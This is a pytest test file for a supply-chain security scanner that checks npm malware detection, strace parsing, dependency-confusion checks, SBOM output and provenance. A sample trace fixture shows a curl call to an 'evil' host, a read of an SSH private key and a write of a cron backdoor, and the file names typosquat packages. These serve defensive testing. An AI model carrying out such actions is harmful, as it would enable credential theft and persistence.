"""Tests for npm analysis, the sandbox trace parser, registries, SBOM,
provenance parsing, and the temporal split."""

import json

import pytest

from supplyguard.demo import make_demo
from supplyguard.features import guess_package_name
from supplyguard.npm_analyzer import analyze_npm_package, node_available
from supplyguard.provenance import _project_from_filename, publisher_info, repo_url
from supplyguard.registry import _Links, check_confusion, file_version, parse_requirements
from supplyguard.sandbox import check_allowed, parse_trace, verdict_for
from supplyguard.sbom import build_sbom
from supplyguard.temporal import sample_date


@pytest.fixture()
def demo(tmp_path):
    return make_demo(tmp_path)


# ---------- npm ----------
def test_npm_benign_clean(demo, monkeypatch):
    monkeypatch.delenv("NODE_PATH", raising=False)
    r = analyze_npm_package(demo["npm_benign"])
    assert r.features["has_setup_py"] == 0 and r.findings == []


def test_npm_malicious_regex_fallback(demo, monkeypatch):
    monkeypatch.setattr("supplyguard.npm_analyzer.node_available", lambda: False)
    f = analyze_npm_package(demo["npm_typosquat"]).features
    assert f["has_setup_py"] == 1 and f["setup_cmdclass"] == 1
    assert f["setup_network_imports"] >= 1 and f["setup_decode_calls"] >= 1
    assert f["shell_calls"] >= 1 and f["env_access"] >= 1


@pytest.mark.skipif(not node_available(), reason="Node.js + acorn not installed")
def test_npm_malicious_acorn(demo):
    r = analyze_npm_package(demo["npm_typosquat"])
    assert r.parser == "acorn"
    assert r.features["exec_calls"] >= 1 and r.features["shell_calls"] >= 1
    assert any("decodes data and executes it" in x for x in r.findings)


def test_npm_scoped_names():
    assert guess_package_name("@babel__core-7.24.0.tgz", "npm") == "@babel/core"


# ---------- sandbox ----------
TRACE = """\
101 execve("/usr/local/bin/python", ["python", "-m", "pip"], 0x0) = 0
102 execve("/usr/bin/curl", ["curl", "http://evil"], 0x0) = 0
102 connect(5, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("203.0.113.9")}, 16) = -1 ENETUNREACH
101 connect(4, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.11")}, 16) = 0
101 openat(AT_FDCWD, "/home/sandbox/.ssh/id_rsa", O_RDONLY|O_CLOEXEC) = -1 ENOENT
101 openat(AT_FDCWD, "/usr/lib/python3/http/__pycache__/cookies.cpython-312.pyc", O_RDONLY) = 3
101 openat(AT_FDCWD, "/etc/cron.d/backdoor", O_WRONLY|O_CREAT|O_TRUNC, 0644) = -1 EROFS
101 openat(AT_FDCWD, "build/lib/x.py", O_WRONLY|O_CREAT, 0644) = 3
"""


def test_trace_parser():
    b = parse_trace(TRACE)
    assert b["remote_endpoints"] == ["203.0.113.9:443"]           # loopback ignored
    assert b["sensitive_file_access"] == ["/home/sandbox/.ssh/id_rsa"]  # cookies.cpython not flagged
    assert "curl" in b["suspicious_processes"]
    assert b["writes_outside_tmp"] == ["/etc/cron.d/backdoor"]    # relative build path ignored
    assert verdict_for(b) == "MALICIOUS BEHAVIOR"


def test_trace_benign():
    b = parse_trace('1 execve("/usr/local/bin/python", ["python"], 0x0) = 0\n')
    assert verdict_for(b) == "NO SUSPICIOUS BEHAVIOR"


def test_sandbox_refuses_real_malware(tmp_path):
    p = tmp_path / "external" / "datadog" / "x.zip"
    p.parent.mkdir(parents=True)
    p.write_bytes(b"x")
    with pytest.raises(PermissionError):
        check_allowed(p)


# ---------- registries ----------
def test_simple_index_parsing():
    p = _Links()
    p.feed('<a href="../../f/acme-billing-1.0.0.tar.gz#sha256=ab">acme-billing-1.0.0.tar.gz</a>')
    assert p.links[0][1] == "acme-billing-1.0.0.tar.gz"
    assert file_version("acme_billing-2.0.1-py3-none-any.whl") == "2.0.1"
    assert file_version("acme-billing-99.0.0.tar.gz") == "99.0.0"


def test_confusion_logic(monkeypatch):
    versions = {("priv", "acme"): ["1.0.0"], ("pub", "acme"): ["99.0.0"],
                ("priv", "solo"): ["1.0"], ("pub", "solo"): []}
    monkeypatch.setattr("supplyguard.registry.index_versions", lambda idx, n, eco="pypi": versions[(idx, n)])
    res = {r["name"]: r["risk"] for r in check_confusion(["acme", "solo"], "priv", "pub")}
    assert res == {"acme": "HIGH", "solo": "OK"}


def test_parse_requirements():
    assert parse_requirements("requests>=2\n# c\n-r other.txt\nnumpy[extra]==1\n") == ["requests", "numpy"]


# ---------- SBOM ----------
def test_sbom_offline(demo):
    bom = build_sbom(demo["requirements"], resolve=False)
    assert bom["bomFormat"] == "CycloneDX" and bom["specVersion"] == "1.5"
    flagged = [c["name"] for c in bom["components"]
               if {"name": "supplyguard:typosquat", "value": "true"} in c["properties"]]
    assert flagged == ["reqeusts"]


def test_sbom_npm(demo):
    bom = build_sbom(demo["npm_project"])
    assert {c["purl"] for c in bom["components"]} == {"pkg:npm/tinyhelper@1.0.0", "pkg:npm/expresss@4.18.2"}


# ---------- provenance ----------
def test_provenance_parsing():
    prov = {"version": 1, "attestation_bundles": [{"publisher": {"kind": "GitHub", "repository": "psf/requests",
            "workflow": "publish.yml"}, "attestations": [{}]}]}
    info = publisher_info(prov)
    assert info["kind"] == "GitHub" and info["n_attestations"] == 1
    assert repo_url(info) == "https://github.com/psf/requests"
    assert publisher_info(None)["kind"] is None
    assert _project_from_filename("python_dateutil-2.9.0-py2.py3-none-any.whl") == "python_dateutil"
    assert _project_from_filename("acme-billing-1.0.0.tar.gz") == "acme-billing"


# ---------- temporal ----------
def test_sample_date():
    assert str(sample_date("x/2024-03-05-evilpkg-v1.0.zip").date()) == "2024-03-05"
    assert sample_date("requests-2.31.0.tar.gz") is None


def test_demo_has_pkg_info(demo):
    import tarfile
    with tarfile.open(demo["confusion_package"]) as tf:
        assert any(m.name.endswith("PKG-INFO") for m in tf.getmembers())
    assert json.loads((demo["npm_typosquat_dir"] / "package.json").read_text())["scripts"]["postinstall"]
